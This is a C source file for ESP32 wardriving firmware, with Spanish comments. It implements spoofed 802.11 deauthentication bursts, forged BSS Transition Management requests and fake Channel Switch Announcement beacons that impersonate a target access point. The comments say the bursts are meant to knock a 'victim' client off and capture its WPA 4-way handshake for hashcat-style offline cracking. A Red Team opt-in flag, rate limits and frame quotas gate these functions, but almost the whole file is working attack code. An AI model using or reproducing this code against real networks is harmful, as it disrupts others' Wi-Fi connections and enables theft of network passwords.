/*
 * deauth_tx — Transmisión controlada de tramas Deauth/Disassoc 802.11.
 *
 * Implementación real solo si CONFIG_WARDRIVE_DEAUTH_ENABLE=y (opt-in Red
 * Team); si no, stub inerte que mantiene el sensor 100 % receive-only.
 */

#include "deauth_tx.h"

#if CONFIG_WARDRIVE_DEAUTH_ENABLE

#include <string.h>

#include "esp_err.h"
#include "esp_log.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/queue.h"
#include "freertos/task.h"

#include "wifi_mgr.h"

static const char *TAG = "DEAUTH_TX";

/* ---------------- Estado: cola + rate limiting + contadores ---------------- */

static QueueHandle_t s_queue = NULL;
static int64_t s_last_burst_us = 0;
static uint32_t s_total_frames = 0;

static deauth_cycle_stats_t s_cycle;

/* Colas y resultados BTM (802.11v): ver deauth_tx.h. */
static QueueHandle_t s_btm_queue = NULL;
static btm_result_t s_btm_result;

/* CSA (802.11h): ver deauth_tx.h. */
static QueueHandle_t s_csa_queue = NULL;
static csa_result_t s_csa_result;

/* Resultado de la última ráfaga (consulta diferida por el canal de control). */
static deauth_result_t s_last_result;

/* ---------------- Trama Deauth (26 bytes) ---------------- */

typedef struct __attribute__((packed)) {
    uint8_t frame_ctrl[2];  /* 0xC0 0x00 deauth · 0xA0 0x00 disassoc */
    uint16_t duration;
    uint8_t addr1[6];       /* Destino: STA o broadcast. */
    uint8_t addr2[6];       /* Transmisor: BSSID del AP. */
    uint8_t addr3[6];       /* BSSID. */
    uint16_t seq_ctrl;
    uint16_t reason;        /* Código de razón (little-endian en aire). */
} dot11_deauth_t;

/* Nota: el destino broadcast (FF:FF:FF:FF:FF:FF) lo rellena el canal de control
 * deauth_udp.c cuando el CLI no especifica una STA concreta. */

/* ---------------- API pública ---------------- */

void deauth_tx_init(void)
{
    memset(&s_cycle, 0, sizeof(s_cycle));
    memset(&s_last_result, 0, sizeof(s_last_result));
    s_queue = xQueueCreate(DEAUTH_QUEUE_DEPTH, sizeof(deauth_request_t));
    if (s_queue == NULL) {
        ESP_LOGE(TAG, "Sin memoria para la cola de deauth");
    }
    /* Cola BTM independiente: permite pedir un BTM sin gastar la cuota de
     * deauth (que en el C5 no sirve de nada porque el driver la rechaza). */
    s_btm_queue = xQueueCreate(DEAUTH_QUEUE_DEPTH, sizeof(btm_request_t));
    if (s_btm_queue == NULL) {
        ESP_LOGW(TAG, "Sin memoria para la cola BTM");
    }
    s_csa_queue = xQueueCreate(DEAUTH_QUEUE_DEPTH, sizeof(csa_request_t));
    if (s_csa_queue == NULL) {
        ESP_LOGW(TAG, "Sin memoria para la cola CSA");
    }
}

bool deauth_tx_quota_available(void)
{
    return s_total_frames < (uint32_t)CONFIG_WARDRIVE_DEAUTH_MAX_TOTAL;
}

bool deauth_tx_enqueue(const deauth_request_t *req)
{
    if (s_queue == NULL || req == NULL) {
        return false;
    }
    if (!deauth_tx_quota_available()) {
        s_cycle.rejected++;
        ESP_LOGW(TAG, "Cuota por arranque agotada (%u tramas)", s_total_frames);
        return false;
    }
    int64_t ahora = esp_timer_get_time();
    if (s_last_burst_us != 0 &&
        (ahora - s_last_burst_us) < (int64_t)CONFIG_WARDRIVE_DEAUTH_MIN_PERIOD_S * 1000000LL) {
        s_cycle.rejected++;
        ESP_LOGW(TAG, "Rate-limit: período mínimo %d s entre ráfagas",
                 CONFIG_WARDRIVE_DEAUTH_MIN_PERIOD_S);
        return false;
    }
    if (xQueueSend(s_queue, req, 0) != pdTRUE) {
        s_cycle.rejected++;
        ESP_LOGW(TAG, "Cola de deauth llena");
        return false;
    }
    return true;
}

void deauth_tx_service(deauth_cycle_stats_t *out)
{
    if (out != NULL) {
        memset(out, 0, sizeof(*out));
    }
    if (s_queue == NULL) {
        return;
    }

    deauth_request_t req;
    while (xQueueReceive(s_queue, &req, 0) == pdTRUE) {
        /* Recordar el canal actual (STA asociada al hotspot) para restaurar. */
        uint8_t canal_actual = 0;
        wifi_second_chan_t segundo = WIFI_SECOND_CHAN_NONE;
        bool asociada = (esp_wifi_get_channel(&canal_actual, &segundo) == ESP_OK);

        /* Canal válido en 2.4 GHz (1-14) o 5 GHz (36-177, paso 4). En 5 GHz
         * el canal secundario se deduce del primario (HT40/80), así que se
         * pasa siempre WIFI_SECOND_CHAN_NONE. */
        /* Fijar la radio en el canal del objetivo y bloquear tanto la
         * reconexión al hotspot como el barrido del scanner: si la radio se
         * mueve antes de que la víctima reasocie, el handshake se pierde. */
        wifi_mgr_lock_channel(req.channel);

        dot11_deauth_t trama = {
            .frame_ctrl = {0xC0, 0x00},
            /* Duration a 0: el driver del C5 valida el frame control y rechaza
             * valores no nulos en tramas de gestión (ESP_ERR_INVALID_ARG). */
            .duration = 0x0000,
        };
        memcpy(trama.addr1, req.sta, 6);
        memcpy(trama.addr2, req.bssid, 6);
        memcpy(trama.addr3, req.bssid, 6);
        trama.seq_ctrl = 0x0F00;
        trama.reason = req.reason;

        uint32_t enviadas = 0;
        int32_t ultimo_err = 0;
        for (uint8_t i = 0; i < req.count; i++) {
            esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, &trama, sizeof(trama), false);
            if (e == ESP_OK) {
                enviadas++;
            } else {
                ultimo_err = (int32_t)e;
            }
            vTaskDelay(pdMS_TO_TICKS(CONFIG_WARDRIVE_DEAUTH_BURST_SPACING_MS));
        }

        /* Publicar el resultado para el comando UDP "deauth_result": así el
         * operador sabe si el driver aceptó la ráfaga SIN abrir el puerto serie
         * (abrirlo reinicia el USB-Serial-JTAG del C5 y aborta la prueba). */
        s_last_result.seq++;
        s_last_result.frames = enviadas;
        s_last_result.requested = req.count;
        s_last_result.last_err = ultimo_err;
        memcpy(s_last_result.bssid, req.bssid, 6);
        s_last_result.channel = req.channel;
        s_last_result.reason = req.reason;

        s_last_burst_us = esp_timer_get_time();
        s_total_frames += enviadas;
        s_cycle.frames += enviadas;
        s_cycle.bursts++;
        if (out != NULL) {
            out->frames += enviadas;
            out->bursts += 1;
        }
        ESP_LOGW(TAG, "Ráfaga ejecutada: %u/%u tramas -> BSSID (ch %u, razón %u). Total boot: %u/%u",
                 (unsigned)enviadas, req.count, req.channel, req.reason,
                 s_total_frames, (unsigned)CONFIG_WARDRIVE_DEAUTH_MAX_TOTAL);

        /*
         * LINGER: permanecer en el canal del objetivo para que el sniffer
         * promiscuo capture el 4-way handshake. Aquí está la clave: el cliente
         * víctima tarda entre 10 y ~800 ms en reasociarse, así que si volvemos
         * al hotspot inmediatamente los mensajes EAPOL M1/M2 se pierden y no
         * hay ningún par que exportar a hc22000.
         *
         * Mientras dura el linger, wifi_mgr NO debe reconectar al hotspot
         * (cambiaría el canal y abortaría la captura): lo bloqueamos antes de
         * sintonizar y lo liberamos al restaurar.
         */
        ESP_LOGI(TAG, "Escuchando %d ms en ch %u para capturar el handshake...",
                 CONFIG_WARDRIVE_DEAUTH_LINGER_MS, req.channel);
        vTaskDelay(pdMS_TO_TICKS(CONFIG_WARDRIVE_DEAUTH_LINGER_MS));

        /* Liberar el bloqueo: wifi_mgr podrá reconectar al hotspot (lo que
         * devuelve la radio a su canal) y el scanner reanudar los barridos. */
        wifi_mgr_unlock_channel();
        if (asociada && canal_actual >= 1) {
            esp_wifi_set_channel(canal_actual, segundo);
        }
        wifi_mgr_resume_connect_after_scan();
        vTaskDelay(pdMS_TO_TICKS(50));
    }

    if (out != NULL) {
        out->rejected = s_cycle.rejected;
    }
    s_cycle.rejected = 0;
}

bool deauth_tx_last_result(deauth_result_t *out)
{
    if (out == NULL || s_last_result.seq == 0) {
        return false;
    }
    *out = s_last_result;
    return true;
}

/* ---------------- Sonda de tipos de trama ---------------- */

static deauth_probe_t s_last_probe;
static bool s_have_probe = false;

void deauth_tx_probe(deauth_probe_t *out)
{
    if (out == NULL) {
        return;
    }
    memset(out, 0, sizeof(*out));

    uint8_t canal_actual = 0;
    wifi_second_chan_t segundo = WIFI_SECOND_CHAN_NONE;
    bool asociada = (esp_wifi_get_channel(&canal_actual, &segundo) == ESP_OK);

    /* Trama de 26 B genérica; sólo cambia el frame control (tipo/subtipo). */
    static const struct {
        uint8_t fc0;
        uint8_t fc1;
    } pruebas[DEAUTH_PROBE_COUNT] = {
        {0xC0, 0x00}, /*  0: deauth          (mgmt, subtipo 12) */
        {0x00, 0x00}, /*  1: assoc request   (mgmt, subtipo 0)  */
        {0xB0, 0x00}, /*  2: auth            (mgmt, subtipo 11) */
        {0xD0, 0x00}, /*  3: action          (mgmt, subtipo 13) */
        {0x80, 0x00}, /*  4: beacon           (mgmt, subtipo 8)  */
        {0x08, 0x00}, /*  5: data            (data, no-QoS)      */
    };

    for (int i = 0; i < DEAUTH_PROBE_COUNT; i++) {
        dot11_deauth_t t = {0};
        t.frame_ctrl[0] = pruebas[i].fc0;
        t.frame_ctrl[1] = pruebas[i].fc1;
        t.duration = 0;
        /* addr1 = destino broadcast, addr2/addr3 = BSSID del AP propio. */
        memset(t.addr1, 0xFF, 6);
        memcpy(t.addr2, s_last_result.bssid, 6);
        memcpy(t.addr3, s_last_result.bssid, 6);
        t.seq_ctrl = 0;
        t.reason = 7;

        esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, &t, sizeof(t), false);
        out->errs[i] = (int32_t)e;
        if (e == ESP_OK) {
            out->accepted_mask |= (1u << i);
        }
        vTaskDelay(pdMS_TO_TICKS(CONFIG_WARDRIVE_DEAUTH_BURST_SPACING_MS));
    }

    s_last_probe = *out;
    s_have_probe = true;
    if (asociada && canal_actual >= 1) {
        esp_wifi_set_channel(canal_actual, segundo);
    }
}

bool deauth_tx_last_probe(deauth_probe_t *out)
{
    if (out == NULL || !s_have_probe) {
        return false;
    }
    *out = s_last_probe;
    return true;
}

/* ---------------- BTM: BSS Transition Management (802.11v) ----------------
 *
 * Formato de la Action frame (IEEE 802.11-2016, 9.6.13 / Figura 9-687):
 *
 *   [MAC header 24 B] [categoria=7] [action=7] [token] [mode] [disassoc_tmr]
 *   [validity_interval] [opclass] [lista de candidatos] [optional subelements]
 *
 * Cada candidato: [BSSID 6][BSSID info 1][opclass 1][channel 1][phy 1]
 *
 * Se envía como "no protegida" (Protected bit = 0), que es lo que los clientes
 * aceptan antes de asociar; BTM se cursa dentro de una sesión ya cifrada, así
 * que los clientes estrictos (PMF obligatorio) la descartarán. Es una
 * aproximación: no se firma con MIC.
 */

#define BTM_CATEGORY_WNM   7
#define BTM_ACTION_BTM_REQ 7

typedef struct __attribute__((packed)) {
    uint8_t frame_ctrl[2];  /* 0xD0 0x00: management, action */
    uint16_t duration;
    uint8_t addr1[6];       /* cliente destino */
    uint8_t addr2[6];       /* BSSID ("venimos del AP") */
    uint8_t addr3[6];       /* BSSID */
    uint16_t seq_ctrl;
    /* cuerpo de la action frame */
    uint8_t category;       /* 7 = WNM */
    uint8_t action;         /* 7 = BSS Transition Management Request */
    uint8_t dialog_token;
    uint8_t request_mode;   /* bit0=Preferred Candidate Set incluido */
    uint16_t disassoc_timer;
    uint8_t validity_interval;
    /* un candidato único */
    uint8_t cand_bssid[6];
    uint8_t cand_bssid_info;
    uint8_t cand_opclass;
    uint8_t cand_channel;
    uint8_t cand_phy;
} btm_action_t;

bool btm_tx_enqueue(const btm_request_t *req)
{
    if (s_btm_queue == NULL || req == NULL || req->count == 0) {
        return false;
    }
    return xQueueSend(s_btm_queue, req, 0) == pdTRUE;
}

bool btm_tx_last_result(btm_result_t *out)
{
    if (out == NULL || s_btm_result.seq == 0) {
        return false;
    }
    *out = s_btm_result;
    return true;
}

/* Ejecuta las peticiones BTM encoladas (llamado desde el task de escaneo). */
void btm_tx_service(void)
{
    if (s_btm_queue == NULL) {
        return;
    }
    btm_request_t req;
    while (xQueueReceive(s_btm_queue, &req, 0) == pdTRUE) {
        uint8_t canal_actual = 0;
        wifi_second_chan_t segundo = WIFI_SECOND_CHAN_NONE;
        bool asociada = (esp_wifi_get_channel(&canal_actual, &segundo) == ESP_OK);

        wifi_mgr_lock_channel(req.channel);

        btm_action_t t = {0};
        t.frame_ctrl[0] = 0xD0;   /* management, action */
        t.frame_ctrl[1] = 0x00;
        t.duration = 0;
        memcpy(t.addr1, req.sta, 6);
        memcpy(t.addr2, req.bssid, 6);
        memcpy(t.addr3, req.bssid, 6);
        t.seq_ctrl = 0;
        t.category = BTM_CATEGORY_WNM;
        t.action = BTM_ACTION_BTM_REQ;
        t.dialog_token = 1;
        t.request_mode = 0x01;      /* Preferred Candidate Set incluido */
        t.disassoc_timer = 0x0000;  /* no forzar desasociación explícita */
        t.validity_interval = 0xFF; /* sin caducidad */
        memcpy(t.cand_bssid, req.cand, 6);
        /* BSSID info: bit0 = preferido, sin "abridged" ni perfil */
        t.cand_bssid_info = 0x01;
        t.cand_opclass = req.cand_opclass ? req.cand_opclass : 81;
        t.cand_channel = req.cand_chan;
        t.cand_phy = 0;             /* sin restricción de tipo PHY */

        uint32_t enviadas = 0;
        int32_t ultimo_err = 0;
        for (uint8_t i = 0; i < req.count; i++) {
            esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, &t, sizeof(t), false);
            if (e == ESP_OK) {
                enviadas++;
            } else {
                ultimo_err = (int32_t)e;
            }
            vTaskDelay(pdMS_TO_TICKS(CONFIG_WARDRIVE_DEAUTH_BURST_SPACING_MS));
        }

        s_btm_result.seq++;
        s_btm_result.frames = enviadas;
        s_btm_result.requested = req.count;
        s_btm_result.last_err = ultimo_err;
        memcpy(s_btm_result.sta, req.sta, 6);

        ESP_LOGW(TAG, "BTM enviado: %u/%u action frames -> %02X:%02X:%02X:%02X:%02X:%02X "
                 "(ch %u, err %d)",
                 (unsigned)enviadas, (unsigned)req.count,
                 req.sta[0], req.sta[1], req.sta[2],
                 req.sta[3], req.sta[4], req.sta[5],
                 (unsigned)req.channel, (int)ultimo_err);

        wifi_mgr_unlock_channel();
        if (asociada && canal_actual >= 1) {
            esp_wifi_set_channel(canal_actual, segundo);
        }
        wifi_mgr_resume_connect_after_scan();
    }
}

/* ---------------- CSA: Channel Switch Announcement (802.11h) --------------- *
 *
 * Beacon con el IE 37 (Channel Switch Announcement):
 *
 *   [MAC header 24 B][FCS excluido][fixed 12 B][IE 0=SSID][IE 1=Rates]
 *   [IE 37 = CSA: id, len=3, mode, new_channel, count]
 *   [IE 3 = DS Parameter: canal actual]
 *
 * El driver del C5 acepta beacons (deauth_probe: "beacon":0), y no hace falta
 * PMF porque los beacons van en claro.
 */

#define CSA_IE_ID 37

typedef struct __attribute__((packed)) {
    /* MAC header (24 B) */
    uint8_t frame_ctrl[2];   /* 0x80 0x00: beacon */
    uint16_t duration;
    uint8_t addr1[6];        /* broadcast */
    uint8_t addr2[6];        /* BSSID (transmisor) */
    uint8_t addr3[6];        /* BSSID */
    uint16_t seq_ctrl;
    /* cuerpo fijo del beacon (12 B) */
    uint8_t timestamp[8];
    uint16_t beacon_interval;
    uint16_t capability;
    /* IEs */
    uint8_t ssid_ie_id;      /* 0 */
    uint8_t ssid_ie_len;
    uint8_t ssid[32];
    uint8_t rates_ie_id;     /* 1 */
    uint8_t rates_ie_len;
    uint8_t rates[4];
    uint8_t csa_ie_id;       /* 37 */
    uint8_t csa_ie_len;      /* 3 */
    uint8_t csa_mode;        /* 1 = el AP deja de transmitir hasta el switch */
    uint8_t csa_new_channel;
    uint8_t csa_count;
    uint8_t ds_ie_id;        /* 3 */
    uint8_t ds_ie_len;       /* 1 */
    uint8_t ds_channel;      /* canal actual */
} csa_beacon_t;

bool csa_tx_enqueue(const csa_request_t *req)
{
    if (s_csa_queue == NULL || req == NULL || req->count == 0) {
        return false;
    }
    return xQueueSend(s_csa_queue, req, 0) == pdTRUE;
}

bool csa_tx_last_result(csa_result_t *out)
{
    if (out == NULL || s_csa_result.seq == 0) {
        return false;
    }
    *out = s_csa_result;
    return true;
}

void csa_tx_service(void)
{
    if (s_csa_queue == NULL) {
        return;
    }
    csa_request_t req;
    while (xQueueReceive(s_csa_queue, &req, 0) == pdTRUE) {
        uint8_t canal_actual = 0;
        wifi_second_chan_t segundo = WIFI_SECOND_CHAN_NONE;
        bool asociada = (esp_wifi_get_channel(&canal_actual, &segundo) == ESP_OK);

        /* El beacon debe salir por el canal del AP, no por el nuestro. */
        wifi_mgr_lock_channel(req.channel);

        csa_beacon_t b = {0};
        b.frame_ctrl[0] = 0x80;   /* management, beacon */
        b.frame_ctrl[1] = 0x00;
        b.duration = 0;
        memset(b.addr1, 0xFF, 6);
        memcpy(b.addr2, req.bssid, 6);
        memcpy(b.addr3, req.bssid, 6);
        b.seq_ctrl = 0;
        b.beacon_interval = 0x0064;  /* 100 TU = 102,4 ms, el valor típico */
        b.capability = 0x0411;       /* ESS | Privacy | ShortPreamble */

        uint8_t slen = req.ssid_len;
        if (slen > sizeof(b.ssid)) {
            slen = sizeof(b.ssid);
        }
        b.ssid_ie_id = 0;
        b.ssid_ie_len = slen;
        memcpy(b.ssid, req.ssid, slen);

        b.rates_ie_id = 1;
        b.rates_ie_len = 4;
        static const uint8_t krates[4] = {0x82, 0x84, 0x8B, 0x96};
        memcpy(b.rates, krates, 4);

        b.csa_ie_id = CSA_IE_ID;
        b.csa_ie_len = 3;
        b.csa_mode = 1;
        b.csa_new_channel = req.new_channel;
        b.csa_count = 3;   /* cambia tras 3 beacons */

        b.ds_ie_id = 3;
        b.ds_ie_len = 1;
        b.ds_channel = req.channel;

        /* Longitud real: cabecera + 12 fijos + SSID + rates + CSA + DS. */
        size_t len = 2 + 2 + 6 + 6 + 6 + 2 + 12 +
                     (2 + slen) + (2 + 4) + (2 + 3) + (2 + 1);

        uint32_t enviadas = 0;
        int32_t ultimo_err = 0;
        for (uint8_t i = 0; i < req.count; i++) {
            esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, &b, len, false);
            if (e == ESP_OK) {
                enviadas++;
            } else {
                ultimo_err = (int32_t)e;
            }
            vTaskDelay(pdMS_TO_TICKS(100));  /* ~1 beacon cada 100 ms */
        }

        s_csa_result.seq++;
        s_csa_result.frames = enviadas;
        s_csa_result.requested = req.count;
        s_csa_result.last_err = ultimo_err;
        s_csa_result.new_channel = req.new_channel;

        ESP_LOGW(TAG, "CSA enviado: %u/%u beacons (ch %u -> %u, err %d)",
                 (unsigned)enviadas, (unsigned)req.count,
                 (unsigned)req.channel, (unsigned)req.new_channel,
                 (int)ultimo_err);

        wifi_mgr_unlock_channel();
        if (asociada && canal_actual >= 1) {
            esp_wifi_set_channel(canal_actual, segundo);
        }
        wifi_mgr_resume_connect_after_scan();
    }
}

#else /* !CONFIG_WARDRIVE_DEAUTH_ENABLE: stubs inertes */

#include <string.h>

void deauth_tx_init(void) {}
bool deauth_tx_quota_available(void) { return false; }
bool deauth_tx_enqueue(const deauth_request_t *req) { (void)req; return false; }
void deauth_tx_service(deauth_cycle_stats_t *out)
{
    if (out != NULL) {
        memset(out, 0, sizeof(*out));
    }
}
bool deauth_tx_last_result(deauth_result_t *out) { (void)out; return false; }
void deauth_tx_probe(deauth_probe_t *out)
{
    if (out != NULL) {
        memset(out, 0, sizeof(*out));
    }
}
bool deauth_tx_last_probe(deauth_probe_t *out) { (void)out; return false; }
bool btm_tx_enqueue(const btm_request_t *req) { (void)req; return false; }
bool btm_tx_last_result(btm_result_t *out) { (void)out; return false; }
void btm_tx_service(void) {}
bool csa_tx_enqueue(const csa_request_t *req) { (void)req; return false; }
bool csa_tx_last_result(csa_result_t *out) { (void)out; return false; }
void csa_tx_service(void) {}

#endif /* CONFIG_WARDRIVE_DEAUTH_ENABLE */
